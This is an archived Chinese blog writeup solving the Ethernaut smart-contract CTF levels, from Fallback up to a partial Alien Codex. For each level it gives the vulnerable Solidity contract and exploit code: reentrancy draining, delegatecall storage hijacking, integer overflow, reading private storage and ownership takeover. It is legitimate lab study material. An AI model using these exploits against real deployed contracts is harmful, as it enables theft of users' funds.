---
title: Ethernaut Writeup
author: X1r0z
blog_name: X1r0z Blog
blog_url: https://exp10it.io/
source_url: https://exp10it.io/posts/ethernaut-writeup
published_at: '2024-04-22'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- Blockchain
- Ethereum
- Solidity
summary: Ethernaut Writeup
license: 版权归原作者所有
content_hash: sha256:6f7fff381fa4979c0a112760ca937dd0b1857983590ce77e9c97041b18b45077
---

> **原文标题**：Ethernaut Writeup
> **作者 / 博客**：X1r0z（[X1r0z Blog](https://exp10it.io/)）
> **原文链接**：<https://exp10it.io/posts/ethernaut-writeup>
> **发布日期**：2024-04-22 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

> Java 太卷了, 找点新的学习方向, 学习一些 Blockchain 的内容

区块链 (Blockchain) 现如今的生态很大一部分都要归功于以太坊 (Ethereum), 基于以太坊的编程语言是 Solidity

Solidity 是一种强类型的静态语言, 语法上类似 JavaScript, 用于编写智能合约, 其编译后的内容被称为 EVM 字节码

智能合约是一种运行在以太坊区块链上的程序, 其运行环境被称为 EVM (Ethereum Virtual Machine)

Ethernaut 是一套由 OpenZeppelin 提供的智能合约漏洞靶场

官网: <https://ethernaut.openzeppelin.com/>

GitHub: <https://github.com/OpenZeppelin/ethernaut>

花了一段时间全部刷完了, 题目质量很高, 截图纪念一下

![image-20240501200023047](./images/01.webp)

## Table of contents

Open Table of contents

- [Fallback](#fallback)
- [Fallout](#fallout)
- [Coin Flip](#coin-flip)
- [Telephone](#telephone)
- [Token](#token)
- [Delegation](#delegation)
- [Force](#force)
- [Vault](#vault)
- [King](#king)
- [Re-entrancy](#re-entrancy)
- [Elevator](#elevator)
- [Privacy](#privacy)
- [Gatekeeper One](#gatekeeper-one)
- [Gatekeeper Two](#gatekeeper-two)
- [Naught Coin](#naught-coin)
- [Preservation](#preservation)
- [Recovery](#recovery)
- [MagicNumber](#magicnumber)
- [Alien Codex](#alien-codex)
- [Denial](#denial)
- [Shop](#shop)
- [Dex](#dex)
- [Dex Two](#dex-two)
- [Puzzle Wallet](#puzzle-wallet)
- [Motorbike](#motorbike)
- [DoubleEntryPoint](#doubleentrypoint)
- [Good Samaritan](#good-samaritan)
- [Gatekeeper Three](#gatekeeper-three)
- [Switch](#switch)
- [HigherOrder](#higherorder)
- [Stake](#stake)

## Fallback

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Fallback {
    mapping(address => uint256) public contributions;
    address public owner;

    constructor() {
        owner = msg.sender;
        contributions[msg.sender] = 1000 * (1 ether);
    }

    modifier onlyOwner() {
        require(msg.sender == owner, "caller is not the owner");
        _;
    }

    function contribute() public payable {
        require(msg.value < 0.001 ether);
        contributions[msg.sender] += msg.value;
        if (contributions[msg.sender] > contributions[owner]) {
            owner = msg.sender;
        }
    }

    function getContribution() public view returns (uint256) {
        return contributions[msg.sender];
    }

    function withdraw() public onlyOwner {
        payable(owner).transfer(address(this).balance);
    }

    receive() external payable {
        require(msg.value > 0 && contributions[msg.sender] > 0);
        owner = msg.sender;
    }
}
```

条件:

1. 获得这个合约的所有权
2. 把他的余额减到 0

Solution

```javascript
// transfer 1 wei when invoking contribute method
await contract.contribute({value: 1});

// transfer 1 wei, and the receive method will be invoked
await contract.sendTransaction({value: 1});
// also: await contract.send(1)

// check owner address
await contract.owner()

// withdraw all balance
await contract.withdraw();

// check contract balance
await getBalance(contract.address);
```

## Fallout

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.6.0;

import "openzeppelin-contracts-06/math/SafeMath.sol";

contract Fallout {
    using SafeMath for uint256;

    mapping(address => uint256) allocations;
    address payable public owner;

    // constructor
    function Fal1out() public payable {
        owner = msg.sender;
        allocations[owner] = msg.value;
    }

    modifier onlyOwner() {
        require(msg.sender == owner, "caller is not the owner");
        _;
    }

    function allocate() public payable {
        allocations[msg.sender] = allocations[msg.sender].add(msg.value);
    }

    function sendAllocation(address payable allocator) public {
        require(allocations[allocator] > 0);
        allocator.transfer(allocations[allocator]);
    }

    function collectAllocations() public onlyOwner {
        msg.sender.transfer(address(this).balance);
    }

    function allocatorBalance(address allocator) public view returns (uint256) {
        return allocations[allocator];
    }
}
```

条件: 获得合约所有权

旧版 Solidity 的 construtor 需要使用与合约同名的方法来定义, 而, 这里的 `Fal1out` 和合约名 `Fallout` 对不上, 所以并不是 constructor, 因此可以任意调用

Solution

```javascript
// owner is 0x0000000000000000000000000000000000000000
await contract.owner();

// set owner
await contract.Fal1out();
```

## Coin Flip

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract CoinFlip {
    uint256 public consecutiveWins;
    uint256 lastHash;
    uint256 FACTOR = 57896044618658097711785492504343953926634992332820282019728792003956564819968;

    constructor() {
        consecutiveWins = 0;
    }

    function flip(bool _guess) public returns (bool) {
        uint256 blockValue = uint256(blockhash(block.number - 1));

        if (lastHash == blockValue) {
            revert();
        }

        lastHash = blockValue;
        uint256 coinFlip = blockValue / FACTOR;
        bool side = coinFlip == 1 ? true : false;

        if (side == _guess) {
            consecutiveWins++;
            return true;
        } else {
            consecutiveWins = 0;
            return false;
        }
    }
}
```

条件: 需要连续猜对十次 (consecutiveWins = 10)

考察伪随机数, block.number 在区块链上是公开的, 也就是说可以预测 side 的值

至于为什么是 `block.number - 1` 然后计算 blockhash

<https://stackoverflow.com/questions/76926259/solidity-how-to-get-latest-mined-blocks-number-and-hash-value>

![image-20240420185858119](./images/02.webp)

只需要部署一个合约, 然后在该合约内调用 CoinFlip 合约的 flip 方法, 这样就能保证两个合约获取到的 block.number 完全一致, 然后每隔一段时间执行, 连续执行十次即可

Solution

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Attack {
    address addr;
    uint256 FACTOR = 57896044618658097711785492504343953926634992332820282019728792003956564819968;
    event Result(bool, bool);

    constructor(address _addr) {
        addr = _addr;
    }

    function flip() external {
        uint256 blockValue = uint256(blockhash(block.number - 1));
        uint256 coinFlip = blockValue / FACTOR;
        bool side = coinFlip == 1 ? true : false;

        (bool success, bytes memory data) = addr.call(abi.encodeWithSignature("flip(bool)", side));
        emit Result(success, abi.decode(data, (bool)));
    }
}
```

## Telephone

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Telephone {
    address public owner;

    constructor() {
        owner = msg.sender;
    }

    function changeOwner(address _owner) public {
        if (tx.origin != msg.sender) {
            owner = _owner;
        }
    }
}
```

条件: 获得合约所有权

tx.origin: 交易的发起人

msg.sender: 合约的调用者

例如 `A (EOA) -> B (contract) -> C (contract)`, 那么对于合约 C 来说, tx.origin 为外部账户 A 的地址, 而 msg.sender 为合约 B 的地址

Solution

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

// ...

contract Attack {
    Telephone telephone;
    address owner;

    constructor(address _addr) {
        telephone = Telephone(_addr);
        owner = msg.sender;
    }

    function changeOwner() external {
        telephone.changeOwner(msg.sender);
    }
}
```

## Token

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.6.0;

contract Token {
    mapping(address => uint256) balances;
    uint256 public totalSupply;

    constructor(uint256 _initialSupply) public {
        balances[msg.sender] = totalSupply = _initialSupply;
    }

    function transfer(address _to, uint256 _value) public returns (bool) {
        require(balances[msg.sender] - _value >= 0);
        balances[msg.sender] -= _value;
        balances[_to] += _value;
        return true;
    }

    function balanceOf(address _owner) public view returns (uint256 balance) {
        return balances[_owner];
    }
}
```

条件: 增加代币数量

Solidity < 0.8 时没有内置 SafeMath 库, 存在经典的整数溢出问题

Solution

```javascript
// total supply is 21000000
await contract.totalSupply();

// current balance is 20
await contract.balanceOf(player);

// int overflow
await contract.transfer("0x0000000000000000000000000000000000000001", "200");

// current balance is 115792089237316195423570985008687907853269984665640564039457584007913129639756
(await contract.balanceOf(player)).toString();
```

## Delegation

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Delegate {
    address public owner;

    constructor(address _owner) {
        owner = _owner;
    }

    function pwn() public {
        owner = msg.sender;
    }
}

contract Delegation {
    address public owner;
    Delegate delegate;

    constructor(address _delegateAddress) {
        delegate = Delegate(_delegateAddress);
        owner = msg.sender;
    }

    fallback() external {
        (bool result,) = address(delegate).delegatecall(msg.data);
        if (result) {
            this;
        }
    }
}
```

条件: 申明你对你创建实例的所有权

<https://solidity-by-example.org/delegatecall/>

Solidity By Example 对 delegatecall 的解释我感觉是最简洁的

> `delegatecall` is a low level function similar to `call`.
>
> When contract `A` executes `delegatecall` to contract `B`, `B`’s code is executed
>
> with contract `A`’s storage, `msg.sender` and `msg.value`.

这题需要通过 delegatecall 将 Delegation 合约的 owner 改成自己

Solution

```javascript
// selector of pwn method is 0xdd365b8b
await contract.sendTransaction({data: "0xdd365b8b"});

// check owner
await contract.owner();
```

## Force

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Force { /*
                   MEOW ?
         /\_/\   /
    ____/ o o \
    /~____  =ø= /
    (______)__m_m)
                   */ }
```

条件: 使合约的余额大于 0

<https://medium.com/@alexsherbuck/two-ways-to-force-ether-into-a-contract-1543c1311c56>

<https://ethereum.stackexchange.com/questions/128021/how-to-send-ether-to-a-contract-even-if-the-contract-doesnt-implement-receive>

两种方法

1. 使用 selfdestruct 强制将某一合约的 balance 转移到目标合约
2. 在目标合约创建前预测其地址, 然后提前往该地址转账

Solution

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

// ...

contract Attack {
    function forceTransfer(address payable _addr) payable external {
        selfdestruct(_addr);
    }
}
```

## Vault

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Vault {
    bool public locked;
    bytes32 private password;

    constructor(bytes32 _password) {
        locked = true;
        password = _password;
    }

    function unlock(bytes32 _password) public {
        if (password == _password) {
            locked = false;
        }
    }
}
```

条件: 打开 Vault (locked = false)

虽然 password 的修饰符是 private, 但在区块链上合约的所有信息都是公开的

在 Etherscan 上可以看到题目合约的状态变化

<https://sepolia.etherscan.io/tx/0xb56a43ed128ddb51e731a7926bc0d1f5c142e0bc8e252037d3ecff19fdfa853e#statechange>

![image-20240421125103431](./images/03.webp)

或者使用 getStorageAt

<https://ethereum.stackexchange.com/questions/13910/how-to-read-a-private-variable-from-a-contract>

Solution

```javascript
// get password
await web3.eth.getStorageAt(instance, 1);

// unlock the vault
await contract.unlock("0x412076657279207374726f6e67207365637265742070617373776f7264203a29");

// check locked state
await contract.locked();
```

## King

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract King {
    address king;
    uint256 public prize;
    address public owner;

    constructor() payable {
        owner = msg.sender;
        king = msg.sender;
        prize = msg.value;
    }

    receive() external payable {
        require(msg.value >= prize || msg.sender == owner);
        payable(king).transfer(msg.value);
        king = msg.sender;
        prize = msg.value;
    }

    function _king() public view returns (address) {
        return king;
    }
}
```

条件: 当你提交实例给关卡时, 关卡会重新申明王位. 你需要阻止他重获王位来通过这一关

当前 prize 的值为 0.001 eth

```javascript
// 0.001 eth
fromWei((await contract.prize()).toString());
```

transfer 转账时如果遇到错误会 revert, 根据这个特性可以使得某个恶意合约成为 king, 该合约的 receive 方法始终 revert

这样其他人在获取王位的时候, 题目合约就会将当前转入的金额 transfer 给恶意合约, 而后者始终 revert, 导致整个方法调用无法成功, 也就保留住了王位

Solution

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

// ...

contract Attack {
    receive() external payable {
        revert("Error");
    }

    function claimKing(address payable addr) external payable {
        addr.call{value: 0.0011 ether}("");
    }
}
```

## Re-entrancy

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.6.12;

import "openzeppelin-contracts-06/math/SafeMath.sol";

contract Reentrance {
    using SafeMath for uint256;

    mapping(address => uint256) public balances;

    function donate(address _to) public payable {
        balances[_to] = balances[_to].add(msg.value);
    }

    function balanceOf(address _who) public view returns (uint256 balance) {
        return balances[_who];
    }

    function withdraw(uint256 _amount) public {
        if (balances[msg.sender] >= _amount) {
            (bool result,) = msg.sender.call{value: _amount}("");
            if (result) {
                _amount;
            }
            balances[msg.sender] -= _amount;
        }
    }

    receive() external payable {}
}
```

条件: 偷走合约的所有资产

合约当前 balance

```javascript
// 0.001 ether
await getBalance(instance);
```

经典的重入攻击

注意题目使用的 Solidity 版本为 0.6.x, 这个版本不存在溢出检查, 因此 withdraw 方法的 `balances[msg.sender] -= _amount` 语句存在溢出风险, 这也是能执行重入的前提

Solution

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.6.12;

import "https://github.com/OpenZeppelin/openzeppelin-contracts/blob/8e0296096449d9b1cd7c5631e917330635244c37/contracts/math/SafeMath.sol";

// ...

contract Attack {
    Reentrance r;
    uint256 amount = 0.001 ether;

    constructor(address payable addr) public {
        r = Reentrance(addr);
    }

    receive() external payable {
        if (address(r).balance >= amount) {
            r.withdraw(amount);
        }
    }

    function attack() external payable {
        r.donate{value: amount}(address(this));
        r.withdraw(amount);
    }

    function withdraw() external {
        msg.sender.transfer(address(this).balance);
    }
}
```

## Elevator

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

interface Building {
    function isLastFloor(uint256) external returns (bool);
}

contract Elevator {
    bool public top;
    uint256 public floor;

    function goTo(uint256 _floor) public {
        Building building = Building(msg.sender);

        if (!building.isLastFloor(_floor)) {
            floor = _floor;
            top = building.isLastFloor(floor);
        }
    }
}
```

条件: 达到大楼顶部 (top = true)

Elevator 合约会调用两次 isLastFloor 方法, 只有当这两次的调用结果返回不同的值时, top 才会被设置成为 true

只需要用一个状态变量保存调用次数即可

Solution

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

interface Building {
    function isLastFloor(uint256) external returns (bool);
}

// ...

contract MyBuilding is Building {
    uint8 n = 0;

    function isLastFloor(uint256 /*_floor*/) external returns (bool b) {
        if (n == 0) {
            b = false;
        } else {
            b = true;
        }
        n += 1;
    }

    function elevate(address _addr) external {
        Elevator elevator = Elevator(_addr);
        elevator.goTo(1);
    }
}
```

## Privacy

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Privacy {
    bool public locked = true;
    uint256 public ID = block.timestamp;
    uint8 private flattening = 10;
    uint8 private denomination = 255;
    uint16 private awkwardness = uint16(block.timestamp);
    bytes32[3] private data;

    constructor(bytes32[3] memory _data) {
        data = _data;
    }

    function unlock(bytes16 _key) public {
        require(_key == bytes16(data[2]));
        locked = false;
    }

    /*
    A bunch of super advanced solidity algorithms...

      ,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`
      .,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,
      *.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^         ,---/V\
      `*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.    ~|__(o.o)
      ^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'  UU  UU
    */
}
```

条件: 解开合约 (locked = false)

需要了解 Solidity 的 storage layout 和 type casting

<https://cylab.be/blog/334/solidity-abi-encoding-explained>

<https://medium.com/@flores.eugenio03/exploring-the-storage-layout-in-solidity-and-how-to-access-state-variables-bf2cbc6f8018>

<https://medium.com/coinmonks/learn-solidity-lesson-22-type-casting-656d164b9991>

Solidity 会将 storage 数据类型存储在一个长度为 2^256 次方的超大型数组内部, 数组的元素被称为 slot, 每个 slot 长度为 32 字节 (bytes32)

根据合约内状态变量的定义顺序, 会将其从小到大安排到对应的 slot

如果某些变量单个的长度不足 32 字节, 则会在总长度允许 (小于 32 字节) 的情况下将它们打包至同一个 slot 内部

通过 Etherscan 查看创建合约的 transaction

![image-20240421185820646](./images/04.webp)

![image-20240421185939875](./images/05.webp)

| slot | variable | value |
| --- | --- | --- |
| 0 | locked (1 byte) | 0x01 |
| 1 | ID (32 bytes) | 0x6624eff4 |
| 2 | awkwardness (2 bytes) + denomination (1 byte) + flattening (1 byte) | 0xeff4, 0xff, 0x0a |
| 3 | data[0] (32 bytes) | … |
| 4 | data[1] (32 bytes) | … |
| 5 | data[2] (32 bytes) | … |

可以看到 slot 2 内打包了多个变量, 按照其定义时的顺序从右往左排布

题目需要拿到 `bytes16(data[2])`, 也就是 `data[2]` 的前 16 个字节

Solution

```javascript
// unlock
await contract.unlock("0x1fd591a77bc974506393fb50d2b9280f");

// check
await contract.locked();
```

## Gatekeeper One

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract GatekeeperOne {
    address public entrant;

    modifier gateOne() {
        require(msg.sender != tx.origin);
        _;
    }

    modifier gateTwo() {
        require(gasleft() % 8191 == 0);
        _;
    }

    modifier gateThree(bytes8 _gateKey) {
        require(uint32(uint64(_gateKey)) == uint16(uint64(_gateKey)), "GatekeeperOne: invalid gateThree part one");
        require(uint32(uint64(_gateKey)) != uint64(_gateKey), "GatekeeperOne: invalid gateThree part two");
        require(uint32(uint64(_gateKey)) == uint16(uint160(tx.origin)), "GatekeeperOne: invalid gateThree part three");
        _;
    }

    function enter(bytes8 _gateKey) public gateOne gateTwo gateThree(_gateKey) returns (bool) {
        entrant = tx.origin;
        return true;
    }
}
```

条件: 注册为一个参赛者 (entrant = tx.origin)

gateOne 很简单, 先看 gateThree, 传入的 gateKey (8 bytes, 64 bits) 需要满足三个条件

1. 低位 4 bytes (32 bits) == 低位 2 bytes (16 bits)
2. 低位 4 bytes (32 bits) != 高位 4 bytes (32 bits)
3. 低位 4 bytes (32 bits) == tx.origin 的低位 2 bytes (16 bits)

其实就是将某个数和 tx.origin 做与运算, 即 `0xffffffff0000ffff`

然后 gateTwo 被调用时需要当前剩余的 gas 能够被 8191 整除

一种方法是手动调试计算 gas 数量, 但是受限于编译器的版本和各种优化, 做起来比较恶心

另一种方法是爆破, 具体的参数的设置还得根据实际场景具体分析, 不过这已经比上面的方法要好很多的, 多试试就行

Solution

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

// ...

contract Attack {
    function attack(address addr) external returns (bool) {
        GatekeeperOne g = GatekeeperOne(addr);
        bytes8 gateKey = bytes8(uint64(uint160(tx.origin))) & 0xffffffff0000ffff;

        for (uint i = 0; i < 500; i ++) {
            try g.enter{gas: 8191 * 3 + i}(gateKey) returns (bool result) {
                return result;
            } catch { }
        }

        return false;
    }
}
```

## Gatekeeper Two

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract GatekeeperTwo {
    address public entrant;

    modifier gateOne() {
        require(msg.sender != tx.origin);
        _;
    }

    modifier gateTwo() {
        uint256 x;
        assembly {
            x := extcodesize(caller())
        }
        require(x == 0);
        _;
    }

    modifier gateThree(bytes8 _gateKey) {
        require(uint64(bytes8(keccak256(abi.encodePacked(msg.sender)))) ^ uint64(_gateKey) == type(uint64).max);
        _;
    }

    function enter(bytes8 _gateKey) public gateOne gateTwo gateThree(_gateKey) returns (bool) {
        entrant = tx.origin;
        return true;
    }
}
```

条件: 注册为一个参赛者 (entrant = tx.origin)

gateOne 通过 tx.origin 和 msg.sender 检查调用方是否为合约

gateTwo 也是 OpenZeppelin 第三方库旧版本判断某个地址否为合约的方式, 但是这个逻辑存在缺陷, 即

- extcodesize > 0: 目标地址一定为合约
- extcodesize = 0: 目标地址可能为合约 (call from constructor) 或外部账户

<https://ethereum.stackexchange.com/questions/15641/how-does-a-contract-find-out-if-another-address-is-a-contract>

gateThree 是一个简单的异或, 根据异或两次会变成原来的值的特性将 msg.sender 与 `0xffffffffffffffff` 异或即可

Solution

```solidity
contract Attack {
    constructor(address addr) {
        GatekeeperTwo g = GatekeeperTwo(addr);
        bytes8 gateKey = bytes8(keccak256(abi.encodePacked(address(this)))) ^ 0xffffffffffffffff;
        g.enter(gateKey);
    }
}
```

## Naught Coin

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "openzeppelin-contracts-08/token/ERC20/ERC20.sol";

contract NaughtCoin is ERC20 {
    // string public constant name = 'NaughtCoin';
    // string public constant symbol = '0x0';
    // uint public constant decimals = 18;
    uint256 public timeLock = block.timestamp + 10 * 365 days;
    uint256 public INITIAL_SUPPLY;
    address public player;

    constructor(address _player) ERC20("NaughtCoin", "0x0") {
        player = _player;
        INITIAL_SUPPLY = 1000000 * (10 ** uint256(decimals()));
        // _totalSupply = INITIAL_SUPPLY;
        // _balances[player] = INITIAL_SUPPLY;
        _mint(player, INITIAL_SUPPLY);
        emit Transfer(address(0), player, INITIAL_SUPPLY);
    }

    function transfer(address _to, uint256 _value) public override lockTokens returns (bool) {
        super.transfer(_to, _value);
    }

    // Prevent the initial owner from transferring tokens until the timelock has passed
    modifier lockTokens() {
        if (msg.sender == player) {
            require(block.timestamp > timeLock);
            _;
        } else {
            _;
        }
    }
}
```

条件: 将您的代币余额变为 0

ERC-20 标准支持将一定数量的代币授权 (approve) 给某个地址 (被授权方), 然后被授权方就能够使用 transferFrom 支配授权方的代币

Solution

```javascript
// current balance: 1000000000000000000000000
(await contract.balanceOf(player)).toString();

// approve to another contract
await contract.approve("0x148258832f9925fC21Cf5B13d5aE21EE1e6ce1F0", "1000000000000000000000000");

// invoke Attack.attack()

// check balance again
(await contract.balanceOf(player)).toString();
```

another contract

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "https://github.com/OpenZeppelin/openzeppelin-contracts/blob/ecd2ca2cd7cac116f7a37d0e474bbb3d7d5e1c4d/contracts/token/ERC20/ERC20.sol";

contract Attack {
    function attack(address addr) external {
        ERC20 coin = ERC20(addr);
        uint256 balance = coin.balanceOf(msg.sender);
        coin.transferFrom(msg.sender, address(this), balance);
    }
}
```

## Preservation

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Preservation {
    // public library contracts
    address public timeZone1Library;
    address public timeZone2Library;
    address public owner;
    uint256 storedTime;
    // Sets the function signature for delegatecall
    bytes4 constant setTimeSignature = bytes4(keccak256("setTime(uint256)"));

    constructor(address _timeZone1LibraryAddress, address _timeZone2LibraryAddress) {
        timeZone1Library = _timeZone1LibraryAddress;
        timeZone2Library = _timeZone2LibraryAddress;
        owner = msg.sender;
    }

    // set the time for timezone 1
    function setFirstTime(uint256 _timeStamp) public {
        timeZone1Library.delegatecall(abi.encodePacked(setTimeSignature, _timeStamp));
    }

    // set the time for timezone 2
    function setSecondTime(uint256 _timeStamp) public {
        timeZone2Library.delegatecall(abi.encodePacked(setTimeSignature, _timeStamp));
    }
}

// Simple library contract to set the time
contract LibraryContract {
    // stores a timestamp
    uint256 storedTime;

    function setTime(uint256 _time) public {
        storedTime = _time;
    }
}
```

条件: 尝试取得合约的所有权

考察 delegatecall 以及 EVM Storage Layout

delegatecall 的原理是根据状态变量的定义顺序去寻找被调用合约对应的 slot 位置, 然后进行访问和修改

而给出的 LibraryContract 与 Preservation 状态变量的定义顺序并不相同, 因此调用 LibraryContract 的 setTime 方法实际上修改的是 LibraryContract 的 timeZone1Library

timeZone1Library 长度为 20 bytes, delegatecall 传入的 _timeStamp 为 32 bytes, bytes20 转换成 bytes32 的时候会往低位补 0

所以可以利用这个缺陷将 timeZone1Library 修改为恶意合约的地址, 然后再通过恶意合约修改 owner 地址

Solution

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract EvilLibraryContract {
    address public timeZone1Library;
    address public timeZone2Library;
    address public owner;
    uint256 storedTime;

    function setTime(uint256 /*_time*/) public {
        owner = msg.sender;
    }
}
```

```javascript
// write EvilLibraryContract address
await contract.setFirstTime("0x25e85981bBF08E2Bb6c5eBCa4ffFAd664B371f0f");

// check address
await contract.timeZone1Library();

// invoke EvilLibraryContract.setTime() via delegatecall
await contract.setFirstTime("123");

// check owner
await contract.owner();
```

## Recovery

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Recovery {
    //generate tokens
    function generateToken(string memory _name, uint256 _initialSupply) public {
        new SimpleToken(_name, msg.sender, _initialSupply);
    }
}

contract SimpleToken {
    string public name;
    mapping(address => uint256) public balances;

    // constructor
    constructor(string memory _name, address _creator, uint256 _initialSupply) {
        name = _name;
        balances[_creator] = _initialSupply;
    }

    // collect ether in return for tokens
    receive() external payable {
        balances[msg.sender] = msg.value * 10;
    }

    // allow transfers of tokens
    function transfer(address _to, uint256 _amount) public {
        require(balances[msg.sender] >= _amount);
        balances[msg.sender] = balances[msg.sender] - _amount;
        balances[_to] = _amount;
    }

    // clean up after ourselves
    function destroy(address payable _to) public {
        selfdestruct(_to);
    }
}
```

条件: 设法调用题目事先部署好的 SimpleToken 合约 (地址未知) 的 destroy 方法

Etherscan 可以看到合约创建合约的 transaction

<https://sepolia.etherscan.io/tx/0x930948bc8c148ad1b2366df8d38ea2710c3b229293e9ae6cf319a4b0748387c1#internal>

![image-20240422123014607](./images/06.webp)

<https://sepolia.etherscan.io/address/0x5e528c4ca6926fc5f33f05614d366f63d0e11559>

另一种方式是通过 Recovery 的地址计算出 SimpleToken 的地址

<https://learnblockchain.cn/2019/06/10/address-compute/>

```python
import web3
# keccak256(address, nonce)
print(web3.Web3.keccak(rlp.encode([0x157760ae6a14880c48397d35f570e7bbf57744ef,1]))[12:])
# 0x5e528c4ca6926fc5f33f05614d366f63d0e11559
```

Solution

![image-20240422123321448](./images/07.webp)

## MagicNumber

```solidity
/ SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract MagicNum {
    address public solver;

    constructor() {}

    function setSolver(address _solver) public {
        solver = _solver;
    }

    /*
    ____________/\\\_______/\\\\\\\\\_____
     __________/\\\\\_____/\\\///////\\\___
      ________/\\\/\\\____\///______\//\\\__
       ______/\\\/\/\\\______________/\\\/___
        ____/\\\/__\/\\\___________/\\\//_____
         __/\\\\\\\\\\\\\\\\_____/\\\//________
          _\///////////\\\//____/\\\/___________
           ___________\/\\\_____/\\\\\\\\\\\\\\\_
            ___________\///_____\///////////////__
    */
}
```

条件: 提供一个合约地址, 该合约最多包含 10 个 opcode, 并在调用 whatIsTheMeaningOfLife 方法时返回数字 42

开摆了, 直接看 writeup

<https://medium.com/coinmonks/ethernaut-lvl-19-magicnumber-walkthrough-how-to-deploy-contracts-using-raw-assembly-opcodes-c50edb0f71a2>

<https://medium.com/zeppelin-blog/deconstructing-a-solidity-contract-part-i-introduction-832efd2d7737>

<https://medium.com/zeppelin-blog/deconstructing-a-solidity-contract-part-ii-creation-vs-runtime-6b9d60ecb44c>

<https://medium.com/zeppelin-blog/deconstructing-a-solidity-contract-part-iii-the-function-selector-6a9b6886ea49>

<https://medium.com/zeppelin-blog/deconstructing-a-solidity-contract-part-iv-function-wrappers-d8e46672b0ed>

<https://medium.com/zeppelin-blog/deconstructing-a-solidity-contract-part-v-function-bodies-2d19d4bef8be>

<https://medium.com/zeppelin-blog/deconstructing-a-solidity-contract-part-vi-the-swarm-hash-70f069e22aef>

合约创建的过程

![img](./images/08.webp)

代码分为两部分

- initialization code
- runtime code

具体讲解看文章就行, 这里就不多说了

runtime code

```asm
PUSH1 0x2a ; store 42 in memory
PUSH1 0x80
MSTORE
PUSH1 0x20 ; return the memory address of 42
PUSH1 0x80
RETURN
```

转成 hex 刚好 10 bytes

```
602a60805260206080f3
```

根据上面几篇文章里介绍的原理, 编写 runtime code 的时候其实无需考虑具体的方法名是什么 (whatIsTheMeaningOfLife)

因为 EVM 执行字节码时永远都是从上至下执行, 而正常合约字节码的开头会根据 calldata 内 selector 的值 JUMPI 到特定的位置, 以此实现不同方法的调用 (路由)

对于这题来说, 只需要返回 42 就行 (RETURN), 也就无需加入针对 selector 的判断

initialization code

```asm
PUSH1 0x0a ; copy runtime code to memory
PUSH1 0x0c
PUSH1 0x00
CODECOPY
PUSH1 0x0a ; return the memory address of code
PUSH1 0x00
RETURN
```

hex

```
600a600c600039600a6000f3
```

最终 hex, 前 12 bytes 为 initialization code, 后 10 bytes 为 runtime code

```
0x600a600c600039600a6000f3602a60805260206080f3
```

Solution

```javascript
// deploy contract
await web3.eth.sendTransaction({from: player, data: "0x600a600c600039600a6000f3602a60805260206080f3"});

// setSolver
await contract.setSolver("0x970AbBa7dFEf31C7A14F53d0aF4DAcb714aDb895");
```

## Alien Codex

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.5.0;

import "../helpers/Ownable-05.sol";

contract AlienCodex is Ownable {
    bool public contact;
    bytes32[] public codex;

    modifier contacted() {
        assert(contact);
        _;
    }

    function makeContact() public {
        contact = true;
    }

    function record(bytes32 _content) public contacted {
        codex.push(_content);
    }

    function retract() public contacted {
        codex.length--;
    }

    function revise(uint256 i, bytes32 _content) public contacted {
        codex[i] = _content;
    }
}
```

条件: 申明所有权

<https://medium.com/@flores.eugenio03/exploring-the-storage-layout-in-solidity-and-how-to-access-state-variables-bf2cbc6f8018>

<https://ethereum.stackexchange.com/questions/63403/in-solidity-how-does-the-slot-assignation-work-for-storage-variables-when-there>

<https://docs.soliditylang.org/en/latest/internals/layout_in_storage.html>

<https://github.com/ethereum/solidity/issues/4802>

首先要知道动态数组在 Solidity Storage 内的布局

![image-20240425203417931](./images/09.webp)

例如数组长度的 slot 为 1, 则计算公式如下

```solidity
function getSlotForArrayElement(uint256 _elementIndex) public pure returns (bytes32) {
    bytes32 startingSlotForArrayElements = keccak256(abi.encode(1));
    return bytes32(uint256(startingSlotForArrayElements) + _elementIndex);
}
```

数组内每个元素的 slot 位置即为 `keccak256(abi.encode(1))` 的值 (也就是数组内第一个元素的 slot 位置) 加上自身的 index

